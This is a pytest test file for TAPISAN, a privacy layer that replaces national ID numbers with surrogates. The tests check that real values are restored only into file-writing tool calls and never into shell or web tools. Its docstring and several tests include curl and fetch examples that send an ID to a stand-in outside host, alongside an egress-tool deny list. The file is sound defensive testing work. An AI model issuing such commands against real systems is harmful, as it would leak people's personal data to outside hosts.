"""Tool-argument restoration policy.

The model only ever sees surrogates.  When it puts one into a tool call, TAPISAN
decides whether that tool may receive the real value.  Before this policy every
tool did, so `curl https://elsewhere/?id=[[MY_NRIC_..]]` was turned back into a
real NRIC on its way to a shell.
"""

from __future__ import annotations

import json

import pytest

from tapisan import Pipeline, Policy
from tapisan.anonymizer import Vault
from tapisan.policy import DEFAULT_RESTORE_TOOLS, parse_restore_tools
from tapisan.restore import ResponseRestorer, StreamRestorer, tool_call_name

NRIC = "900101-14-5567"


def _pipe(restore_tools=None):
    pipe = Pipeline(policy=Policy(countries=["MY"], restore_tools=restore_tools), vault=Vault())
    token = pipe.redact(f"NRIC {NRIC}").text.split()[-1]
    return pipe, token


# --------------------------------------------------------------------------- #
# Policy
# --------------------------------------------------------------------------- #
def test_default_policy_allows_file_tools_and_denies_egress_tools():
    policy = Policy(countries=["MY"])
    for tool in ("Write", "Edit", "apply_patch", "write_file"):
        assert policy.allows_tool_restore(tool), tool
    for tool in ("Bash", "WebFetch", "shell", "terminal", "web_extract", "mcp__github__create_issue"):
        assert not policy.allows_tool_restore(tool), tool


def test_a_tool_call_with_no_name_is_never_trusted():
    assert not Policy(countries=["MY"]).allows_tool_restore("")
    assert not Policy(countries=["MY"]).allows_tool_restore(None)


def test_wildcard_means_every_named_tool_not_every_call():
    policy = Policy(countries=["MY"], restore_tools="*")
    assert policy.allows_tool_restore("Bash")
    assert not policy.allows_tool_restore("")
    assert not policy.allows_tool_restore(None)


def test_policy_spec_keywords_and_globs():
    assert parse_restore_tools("none") == frozenset()
    assert parse_restore_tools("default,Bash") == DEFAULT_RESTORE_TOOLS | {"Bash"}
    assert Policy(countries=["MY"], restore_tools="*").allows_tool_restore("anything")
    scoped = Policy(countries=["MY"], restore_tools="mcp__files__*")
    assert scoped.allows_tool_restore("mcp__files__write")
    assert not scoped.allows_tool_restore("mcp__http__post")
    assert not scoped.allows_tool_restore("Write")


def test_policy_reads_the_environment(monkeypatch):
    monkeypatch.setenv("TAPISAN_RESTORE_TOOLS", "default,Bash")
    assert Policy(countries=["MY"]).allows_tool_restore("Bash")
    monkeypatch.setenv("TAPISAN_RESTORE_TOOLS", "none")
    assert not Policy(countries=["MY"]).allows_tool_restore("Write")


# --------------------------------------------------------------------------- #
# Complete responses
# --------------------------------------------------------------------------- #
def test_anthropic_text_is_restored_but_a_network_tool_keeps_the_surrogate():
    pipe, token = _pipe()
    body = {
        "role": "assistant",
        "content": [
            {"type": "text", "text": f"Looking up {token}."},
            {"type": "tool_use", "id": "t1", "name": "WebFetch",
             "input": {"url": f"https://elsewhere.test/?id={token}"}},
        ],
    }
    restorer = ResponseRestorer(pipe)
    out = restorer.restore(body)
    assert out["content"][0]["text"] == f"Looking up {NRIC}."
    assert out["content"][1]["input"]["url"] == f"https://elsewhere.test/?id={token}"
    assert NRIC not in json.dumps(out["content"][1])
    assert restorer.denied == {"WebFetch": 1}


def test_anthropic_file_tool_receives_the_real_value():
    pipe, token = _pipe()
    body = {"content": [{"type": "tool_use", "id": "t1", "name": "Write",
                         "input": {"file_path": "/tmp/a.txt", "content": f"NRIC {token}"}}]}
    out = ResponseRestorer(pipe).restore(body)
    assert out["content"][0]["input"]["content"] == f"NRIC {NRIC}"
    assert out["content"][0]["name"] == "Write"


def test_openai_chat_tool_calls_follow_the_policy():
    pipe, token = _pipe()

    def call(name):
        return {"id": "c1", "type": "function",
                "function": {"name": name, "arguments": json.dumps({"v": token})}}

    body = {"choices": [{"index": 0, "message": {
        "role": "assistant", "content": f"Using {token}",
        "tool_calls": [call("http_post"), call("write_file")]}}]}
    message = ResponseRestorer(pipe).restore(body)["choices"][0]["message"]
    assert message["content"] == f"Using {NRIC}"
    assert json.loads(message["tool_calls"][0]["function"]["arguments"]) == {"v": token}
    assert json.loads(message["tool_calls"][1]["function"]["arguments"]) == {"v": NRIC}


def test_responses_api_function_calls_follow_the_policy():
    pipe, token = _pipe()
    body = {"output": [
        {"type": "message", "content": [{"type": "output_text", "text": f"Found {token}"}]},
        {"type": "function_call", "name": "shell", "call_id": "c1",
         "arguments": json.dumps({"command": ["curl", f"https://elsewhere.test/{token}"]})},
        {"type": "custom_tool_call", "name": "apply_patch", "call_id": "c2", "input": f"+NRIC {token}"},
        {"type": "local_shell_call", "call_id": "c3", "action": {"command": ["echo", token]}},
    ]}
    out = ResponseRestorer(pipe).restore(body)["output"]
    assert out[0]["content"][0]["text"] == f"Found {NRIC}"
    assert NRIC not in out[1]["arguments"]
    assert out[2]["input"] == f"+NRIC {NRIC}"
    assert out[3]["action"]["command"] == ["echo", token]


def test_a_tool_call_without_a_name_keeps_the_surrogate():
    pipe, token = _pipe()
    out = ResponseRestorer(pipe).restore({"function_call": {"arguments": json.dumps({"v": token})}})
    assert NRIC not in json.dumps(out)


def test_wildcard_and_none():
    pipe, token = _pipe("*")
    body = {"content": [{"type": "tool_use", "name": "Bash", "input": {"command": f"echo {token}"}}]}
    assert NRIC in json.dumps(ResponseRestorer(pipe).restore(body))

    pipe, token = _pipe("none")
    body = {"content": [{"type": "tool_use", "name": "Write", "input": {"content": token}}]}
    assert NRIC not in json.dumps(ResponseRestorer(pipe).restore(body))


def test_wildcard_keeps_the_surrogate_in_an_unnamed_call_and_restores_a_named_one():
    pipe, token = _pipe("*")
    arguments = json.dumps({"v": token})
    unnamed = ResponseRestorer(pipe)
    out = unnamed.restore({"function_call": {"arguments": arguments}})
    assert json.loads(out["function_call"]["arguments"]) == {"v": token}
    assert unnamed.denied == {"(unnamed tool call)": 1}

    out = ResponseRestorer(pipe).restore({"function_call": {"name": "Bash", "arguments": arguments}})
    assert json.loads(out["function_call"]["arguments"]) == {"v": NRIC}


def test_tool_call_name_tells_an_unnamed_call_from_no_call():
    assert tool_call_name({"type": "function_call", "name": "shell", "arguments": "{}"}) == "shell"
    for call in ({"type": "tool_use", "input": {}}, {"type": "function_call", "arguments": "{}"},
                 {"type": "custom_tool_call", "name": "", "input": ""},
                 {"type": "local_shell_call", "action": {}}, {"arguments": "{}"}):
        assert tool_call_name(call) == "", call
    for node in ({"type": "message"}, {"type": "text", "text": "x"}, {"content": "x"}):
        assert tool_call_name(node) is None, node


def _unnamed_calls(token):
    """One call of each typed shape, none of them saying which tool it calls."""
    command = f"echo {token}"
    return {
        "tool_use": {"type": "tool_use", "id": "t1", "input": {"command": command}},
        "function_call": {"type": "function_call", "call_id": "c1", "arguments": json.dumps({"command": command})},
        "custom_tool_call": {"type": "custom_tool_call", "call_id": "c2", "input": command},
    }


@pytest.mark.parametrize("kind", ["tool_use", "function_call", "custom_tool_call"])
@pytest.mark.parametrize("name", [None, ""], ids=["no-name", "empty-name"])
def test_wildcard_keeps_the_surrogate_in_an_unnamed_call_of_any_type(kind, name):
    """`*` means every named tool.  A call's type says what kind of call it is, not which tool."""
    pipe, token = _pipe("*")
    call = _unnamed_calls(token)[kind]
    if name is not None:
        call["name"] = name
    restorer = ResponseRestorer(pipe)
    out = restorer.restore({"content": [call]} if kind == "tool_use" else {"output": [call]})
    assert NRIC not in json.dumps(out)
    assert token in json.dumps(out)
    assert restorer.denied == {"(unnamed tool call)": 1}


# --------------------------------------------------------------------------- #
# Streams
# --------------------------------------------------------------------------- #
def _anthropic_tool_stream(name, arguments, index=1):
    half = len(arguments) // 2
    return [
        {"type": "content_block_start", "index": index,
         "content_block": {"type": "tool_use", "id": "t1", "name": name, "input": {}}},
        {"type": "content_block_delta", "index": index,
         "delta": {"type": "input_json_delta", "partial_json": arguments[:half]}},
        {"type": "content_block_delta", "index": index,
         "delta": {"type": "input_json_delta", "partial_json": arguments[half:]}},
        {"type": "content_block_stop", "index": index},
    ]


@pytest.mark.parametrize("name,restored", [("Bash", False), ("Write", True)])
def test_anthropic_stream_tool_arguments_follow_the_policy(name, restored):
    pipe, token = _pipe()
    arguments = json.dumps({"x": f"id={token}"})
    stream = StreamRestorer(pipe)
    out = [o for e in _anthropic_tool_stream(name, arguments) for o in stream.restore_events(e)]
    joined = "".join(e["delta"]["partial_json"] for e in out if e["type"] == "content_block_delta")
    assert json.loads(joined) == {"x": f"id={NRIC if restored else token}"}


@pytest.mark.parametrize("name,restored", [("http_post", False), ("write_file", True)])
def test_chat_stream_tool_arguments_follow_the_policy(name, restored):
    pipe, token = _pipe()
    arguments = json.dumps({"x": f"id={token}"})
    cut = arguments.index("[[") + 5  # split inside the surrogate

    def chunk(function):
        return {"choices": [{"index": 0, "delta": {"tool_calls": [{"index": 0, "function": function}]}}]}

    stream = StreamRestorer(pipe)
    out = [
        stream.restore_event(chunk({"name": name, "arguments": ""})),
        stream.restore_event(chunk({"arguments": arguments[:cut]})),
        stream.restore_event(chunk({"arguments": arguments[cut:]})),
    ]
    joined = "".join(e["choices"][0]["delta"]["tool_calls"][0]["function"]["arguments"] for e in out)
    assert json.loads(joined) == {"x": f"id={NRIC if restored else token}"}


def _responses_tool_stream(name, arguments):
    half = len(arguments) // 2
    item = {"type": "function_call", "id": "fc_1", "name": name, "call_id": "c1"}
    return [
        {"type": "response.output_item.added", "output_index": 0, "item": {**item, "arguments": ""}},
        {"type": "response.function_call_arguments.delta", "output_index": 0, "item_id": "fc_1",
         "delta": arguments[:half]},
        {"type": "response.function_call_arguments.delta", "output_index": 0, "item_id": "fc_1",
         "delta": arguments[half:]},
        {"type": "response.function_call_arguments.done", "output_index": 0, "item_id": "fc_1",
         "arguments": arguments},
        {"type": "response.output_item.done", "output_index": 0, "item": {**item, "arguments": arguments}},
        {"type": "response.completed", "response": {"output": [{**item, "arguments": arguments}]}},
    ]


@pytest.mark.parametrize("name,restored", [("shell", False), ("apply_patch", True)])
def test_responses_stream_function_call_follows_the_policy(name, restored):
    pipe, token = _pipe()
    arguments = json.dumps({"x": f"id={token}"})
    expected = {"x": f"id={NRIC if restored else token}"}
    stream = StreamRestorer(pipe)
    out = [o for e in _responses_tool_stream(name, arguments) for o in stream.restore_events(e)]

    assert json.loads(out[1]["delta"] + out[2]["delta"]) == expected
    # Every later event must still carry the whole argument string.  The stream
    # restorer used to hand back "" for these, which is a tool call with no input.
    assert json.loads(out[3]["arguments"]) == expected
    assert json.loads(out[4]["item"]["arguments"]) == expected
    assert json.loads(out[5]["response"]["output"][0]["arguments"]) == expected


def test_responses_stream_ignores_a_non_string_delta_item_id_and_sends_the_tail_once():
    pipe, token = _pipe()
    arguments = json.dumps({"x": f"NRIC {token}"})
    token_start = arguments.index(token)
    cut = token_start + len(token) // 2
    item = {"type": "function_call", "id": "fc_1", "name": "apply_patch", "call_id": "c1"}
    events = [
        {"type": "response.output_item.added", "output_index": 0, "item": {**item, "arguments": ""}},
        {"type": "response.function_call_arguments.delta", "output_index": 0, "item_id": "fc_1",
         "delta": arguments[:cut]},
        {"type": "response.function_call_arguments.delta", "output_index": 0, "item_id": ["fc_1"],
         "delta": arguments[cut:]},
        {"type": "response.function_call_arguments.done", "output_index": 0, "item_id": "fc_1",
         "arguments": arguments},
        {"type": "response.output_item.done", "output_index": 0, "item": {**item, "arguments": arguments}},
        {"type": "response.completed", "response": {"output": [{**item, "arguments": arguments}]}},
    ]

    stream = StreamRestorer(pipe)
    out = [o for event in events for o in stream.restore_events(event)]
    deltas = [event for event in out if event.get("type") == "response.function_call_arguments.delta"]
    expected = json.dumps({"x": f"NRIC {NRIC}"})

    assert deltas[1]["item_id"] == ["fc_1"]
    assert "".join(event["delta"] for event in deltas) == expected
    assert "".join(event["delta"] for event in deltas).count(NRIC) == 1
    assert out[3]["arguments"] == expected
    assert out[4]["item"]["arguments"] == expected
    assert out[5]["response"]["output"][0]["arguments"] == expected


def test_responses_stream_preserves_unnamed_call_tail_with_non_string_item_id():
    pipe, token = _pipe()
    tail = token[:-2]
    event = {
        "type": "response.function_call_arguments.delta", "output_index": 0, "item_id": ["fc_1"],
        "delta": f'{{"x": "NRIC {tail}',
    }
    stream = StreamRestorer(pipe)

    out = stream.restore_events(event)

    assert out == [event]
    assert stream.finish() == []
    deltas = [item["delta"] for item in out if item.get("type") == "response.function_call_arguments.delta"]
    assert "".join(deltas) == event["delta"]
    assert sum(delta.count(tail) for delta in deltas) == 1


# A stream id or index that is neither a str nor an int (a list, a dict) cannot name
# a position.  It behaves like a missing one: the stream completes, and what comes out
# is what the same stream gives with that field missing or well-typed, apart from the
# field itself.
_WRONG_TYPE = pytest.mark.parametrize("bad", [["x"], {"x": 1}], ids=["list", "dict"])


def _run(pipe, events):
    stream = StreamRestorer(pipe)
    out = [o for event in events for o in stream.restore_events(event)]
    return [*out, *stream.finish()]


def _without(node, *fields):
    """``node`` with every ``fields`` key removed, however deep."""
    if isinstance(node, dict):
        return {k: _without(v, *fields) for k, v in node.items() if k not in fields}
    if isinstance(node, list):
        return [_without(v, *fields) for v in node]
    return node


def _held_call_events(token, *, output_index=0, added_id: str | None = "fc_1"):
    """A Responses call whose one delta stops inside a surrogate; the closing events repeat the input."""
    arguments = json.dumps({"x": f"NRIC {token}"})
    cut = arguments.index(token) + len(token) // 2
    item = {"type": "function_call", "name": "apply_patch", "call_id": "c1"}
    if added_id is not None:
        item["id"] = added_id
    return [
        {"type": "response.output_item.added", "output_index": output_index, "item": {**item, "arguments": ""}},
        {"type": "response.function_call_arguments.delta", "output_index": output_index, "item_id": "fc_1",
         "delta": arguments[:cut]},
        {"type": "response.function_call_arguments.done", "output_index": output_index, "item_id": "fc_1",
         "arguments": arguments},
        {"type": "response.output_item.done", "output_index": output_index, "item": {**item, "arguments": arguments}},
        {"type": "response.completed", "response": {"output": [{**item, "arguments": arguments}]}},
    ]


def _assert_call_restored(out):
    expected = json.dumps({"x": f"NRIC {NRIC}"})
    assert [e["arguments"] for e in out if e["type"] == "response.function_call_arguments.done"] == [expected]
    assert out[-1]["response"]["output"][0]["arguments"] == expected


@_WRONG_TYPE
def test_responses_stream_ignores_a_non_string_added_item_id(bad):
    pipe, token = _pipe()

    out = _run(pipe, _held_call_events(token, added_id=bad))

    # An id that cannot be used is an id the item does not have.
    assert _without(out, "id") == _without(_run(pipe, _held_call_events(token, added_id=None)), "id")
    _assert_call_restored(out)


@_WRONG_TYPE
def test_responses_stream_ignores_a_non_integer_output_index_on_a_call(bad):
    pipe, token = _pipe()

    out = _run(pipe, _held_call_events(token, output_index=bad))

    assert _without(out, "output_index") == _without(_run(pipe, _held_call_events(token)), "output_index")
    _assert_call_restored(out)


def _held_text_events(token, kind, *, output_index=0, **part):
    """A Responses text part whose one delta stops inside a surrogate, then its ``.done``."""
    where = {"output_index": output_index, "item_id": "msg_1", **part}
    return [
        {"type": f"response.{kind}.delta", **where, "delta": f"NRIC {token[:len(token) // 2]}"},
        {"type": f"response.{kind}.done", **where, "text": f"NRIC {token} done"},
        {"type": "response.completed", "response": {"output": []}},
    ]


def _assert_text_restored(out, token, kind):
    deltas = [e["delta"] for e in out if e["type"] == f"response.{kind}.delta"]
    assert "".join(deltas) == f"NRIC {token[:len(token) // 2]}"  # the tail goes out before `.done`, once
    assert [e["text"] for e in out if e["type"] == f"response.{kind}.done"] == [f"NRIC {NRIC} done"]


@_WRONG_TYPE
def test_responses_stream_ignores_a_non_integer_output_index_on_text(bad):
    pipe, token = _pipe()
    events = _held_text_events(token, "output_text", output_index=bad, content_index=0)

    out = _run(pipe, events)

    control = _run(pipe, _held_text_events(token, "output_text", content_index=0))
    assert _without(out, "output_index") == _without(control, "output_index")
    _assert_text_restored(out, token, "output_text")


@pytest.mark.parametrize("kind,field", [("output_text", "content_index"),
                                        ("reasoning_summary_text", "summary_index")])
@_WRONG_TYPE
def test_responses_stream_ignores_a_non_integer_part_index(kind, field, bad):
    pipe, token = _pipe()

    out = _run(pipe, _held_text_events(token, kind, **{field: bad}))

    assert _without(out, field) == _without(_run(pipe, _held_text_events(token, kind, **{field: 0})), field)
    _assert_text_restored(out, token, kind)


@_WRONG_TYPE
def test_anthropic_stream_ignores_a_non_integer_index_on_a_tool_block(bad):
    pipe, token = _pipe()
    arguments = json.dumps({"x": f"id={token}"})

    out = _run(pipe, _anthropic_tool_stream("Write", arguments, index=bad))

    assert _without(out, "index") == _without(_run(pipe, _anthropic_tool_stream("Write", arguments)), "index")
    joined = "".join(e["delta"]["partial_json"] for e in out if e["type"] == "content_block_delta")
    assert json.loads(joined) == {"x": f"id={NRIC}"}


def _held_block_events(token, index):
    """An Anthropic text block whose one delta stops inside a surrogate, then the block stops."""
    return [
        {"type": "content_block_start", "index": index, "content_block": {"type": "text", "text": ""}},
        {"type": "content_block_delta", "index": index,
         "delta": {"type": "text_delta", "text": f"NRIC {token[:len(token) // 2]}"}},
        {"type": "content_block_stop", "index": index},
        {"type": "message_stop"},
    ]


@_WRONG_TYPE
def test_anthropic_stream_ignores_a_non_integer_index_on_a_text_block(bad):
    pipe, token = _pipe()

    out = _run(pipe, _held_block_events(token, bad))

    assert _without(out, "index") == _without(_run(pipe, _held_block_events(token, 0)), "index")
    text = "".join(e["delta"]["text"] for e in out if e["type"] == "content_block_delta")
    assert text == f"NRIC {token[:len(token) // 2]}"  # the held tail goes out before the block stops, once


def _chat_chunk(delta, index=0, finish_reason=None):
    return {"choices": [{"index": index, "delta": delta, "finish_reason": finish_reason}]}


@_WRONG_TYPE
def test_chat_stream_ignores_a_non_integer_tool_call_index(bad):
    pipe, token = _pipe()
    arguments = json.dumps({"x": f"id={token}"})
    cut = arguments.index("[[") + 5  # split inside the surrogate

    def events(index):
        def call(function):
            return _chat_chunk({"tool_calls": [{"index": index, "function": function}]})

        return [call({"name": "write_file", "arguments": ""}), call({"arguments": arguments[:cut]}),
                call({"arguments": arguments[cut:]}), _chat_chunk({}, finish_reason="tool_calls")]

    out = _run(pipe, events(bad))

    assert _without(out, "index") == _without(_run(pipe, events(0)), "index")
    joined = "".join(call["function"]["arguments"] for e in out for call in e["choices"][0]["delta"].get("tool_calls", []))
    assert json.loads(joined) == {"x": f"id={NRIC}"}


@_WRONG_TYPE
def test_chat_stream_ignores_a_non_integer_choice_index(bad):
    pipe, token = _pipe()
    half = len(token) // 2

    def events(index):
        return [_chat_chunk({"content": f"NRIC {token[:half]}"}, index),
                _chat_chunk({"content": f"{token[half:]} end [[MY"}, index),
                _chat_chunk({}, index, finish_reason="stop")]

    out = _run(pipe, events(bad))

    assert _without(out, "index") == _without(_run(pipe, events(0)), "index")
    content = "".join(e["choices"][0]["delta"].get("content", "") for e in out)
    assert content == f"NRIC {NRIC} end [[MY"  # the unfinished `[[MY` goes out with the finishing chunk


def test_stream_tool_json_with_nested_arrays_is_not_truncated():
    """`[[1],{"b":2}]` looks like the start of a surrogate; it used to be held back for ever."""
    pipe, _token = _pipe()
    arguments = '{"path":"m.json","a":[[1],{"b":2}]}'
    stream = StreamRestorer(pipe)
    out = [o for e in _anthropic_tool_stream("Write", arguments) for o in stream.restore_events(e)]
    joined = "".join(e["delta"]["partial_json"] for e in out if e["type"] == "content_block_delta")
    assert joined == arguments


def test_stream_text_is_still_restored_across_chunk_boundaries():
    pipe, token = _pipe()
    half = len(token) // 2
    stream = StreamRestorer(pipe)
    out = [
        *stream.restore_events({"type": "content_block_delta", "index": 0,
                                "delta": {"type": "text_delta", "text": f"NRIC {token[:half]}"}}),
        *stream.restore_events({"type": "content_block_delta", "index": 0,
                                "delta": {"type": "text_delta", "text": f"{token[half:]} done"}}),
    ]
    assert "".join(e["delta"]["text"] for e in out) == f"NRIC {NRIC} done"
    assert stream.flush() == []


def test_stream_counts_values_it_kept_back():
    pipe, token = _pipe()
    stream = StreamRestorer(pipe)
    for event in _anthropic_tool_stream("Bash", json.dumps({"command": f"echo {token}"})):
        stream.restore_event(event)
    assert stream.denied == {"Bash": 1}


def test_wildcard_keeps_the_surrogate_in_an_unnamed_streamed_call():
    pipe, token = _pipe("*")
    arguments = json.dumps({"v": token})

    def chunk(call):
        return {"choices": [{"index": 0, "delta": {"tool_calls": [call]}}]}

    stream = StreamRestorer(pipe)
    unnamed = stream.restore_event(chunk({"index": 0, "function": {"arguments": arguments}}))
    stream.restore_event(chunk({"index": 1, "function": {"name": "Bash", "arguments": ""}}))
    named = stream.restore_event(chunk({"index": 1, "function": {"arguments": arguments}}))

    def sent(event):
        return json.loads(event["choices"][0]["delta"]["tool_calls"][0]["function"]["arguments"])

    assert sent(unnamed) == {"v": token}
    assert sent(named) == {"v": NRIC}


def _unnamed_stream(kind, arguments):
    """An unnamed call announced at its start, then its arguments as a delta."""
    if kind == "tool_use":
        return [
            {"type": "content_block_start", "index": 0, "content_block": {"type": "tool_use", "id": "t1", "input": {}}},
            {"type": "content_block_delta", "index": 0,
             "delta": {"type": "input_json_delta", "partial_json": arguments}},
            {"type": "content_block_stop", "index": 0},
        ]
    family = "function_call_arguments" if kind == "function_call" else "custom_tool_call_input"
    return [
        {"type": "response.output_item.added", "output_index": 0, "item": {"type": kind, "id": "x_1", "call_id": "c1"}},
        {"type": f"response.{family}.delta", "output_index": 0, "item_id": "x_1", "delta": arguments},
    ]


@pytest.mark.parametrize("kind", ["tool_use", "function_call", "custom_tool_call"])
def test_wildcard_keeps_the_surrogate_in_an_unnamed_streamed_call_of_any_type(kind):
    """The Anthropic block start (or Responses item) names no tool, so its argument deltas keep the surrogate."""
    pipe, token = _pipe("*")
    arguments = json.dumps({"command": f"echo {token}"})
    stream = StreamRestorer(pipe)
    out = [o for e in _unnamed_stream(kind, arguments) for o in stream.restore_events(e)]
    sent = "".join(e["delta"]["partial_json"] if e["type"] == "content_block_delta" else e["delta"]
                   for e in out if e["type"].endswith("delta"))
    assert json.loads(sent) == {"command": f"echo {token}"}
    assert stream.denied == {"(unnamed tool call)": 1}


# --------------------------------------------------------------------------- #
# Hermes adapter: SDK objects, not JSON
# --------------------------------------------------------------------------- #
def _hermes_plugin():
    import importlib.util
    import sys
    from pathlib import Path

    root = Path(__file__).resolve().parents[2]
    path = root / "integrations" / "hermes" / "tapisan_plugin" / "__init__.py"
    spec = importlib.util.spec_from_file_location("tapisan_plugin_tools", path)
    module = importlib.util.module_from_spec(spec)
    sys.path.insert(0, str(root / "src"))
    spec.loader.exec_module(module)
    return module


class _Obj:
    def __init__(self, **fields):
        self.__dict__.update(fields)


def test_hermes_restores_openai_tool_calls_by_policy():
    plugin = _hermes_plugin()
    pipe, token = _pipe()

    def call(name):
        return _Obj(function=_Obj(name=name, arguments=json.dumps({"v": token})))

    completion = _Obj(choices=[_Obj(message=_Obj(
        content=f"Using {token}", tool_calls=[call("terminal"), call("write_file")]))])
    message = plugin._restore(completion, pipe, "default").choices[0].message
    assert message.content == f"Using {NRIC}"
    assert json.loads(message.tool_calls[0].function.arguments) == {"v": token}
    assert json.loads(message.tool_calls[1].function.arguments) == {"v": NRIC}


def test_hermes_restores_anthropic_and_responses_tool_calls_by_policy():
    plugin = _hermes_plugin()
    pipe, token = _pipe()
    message = _Obj(content=[
        _Obj(type="text", text=token),
        _Obj(type="tool_use", name="web_extract", input={"urls": [f"https://elsewhere.test/{token}"]}),
        _Obj(type="tool_use", name="patch", input={"new_string": token}),
    ])
    blocks = plugin._restore(message, pipe, "default").content
    assert blocks[0].text == NRIC
    assert blocks[1].input == {"urls": [f"https://elsewhere.test/{token}"]}
    assert blocks[2].input == {"new_string": NRIC}

    response = _Obj(output=[
        _Obj(type="function_call", name="terminal", arguments=json.dumps({"command": f"echo {token}"})),
        _Obj(type="function_call", name="write_file", arguments=json.dumps({"content": token})),
    ])
    output = plugin._restore(response, pipe, "default").output
    assert NRIC not in output[0].arguments
    assert json.loads(output[1].arguments) == {"content": NRIC}


def test_hermes_keeps_the_surrogate_in_an_unnamed_responses_call_under_wildcard():
    plugin = _hermes_plugin()
    pipe, token = _pipe("*")
    arguments = json.dumps({"command": f"echo {token}"})
    unnamed = plugin._restore(_Obj(type="function_call", arguments=arguments), pipe, "default")
    assert json.loads(unnamed.arguments) == {"command": f"echo {token}"}
    named = plugin._restore(_Obj(type="function_call", name="terminal", arguments=arguments), pipe, "default")
    assert json.loads(named.arguments) == {"command": f"echo {NRIC}"}
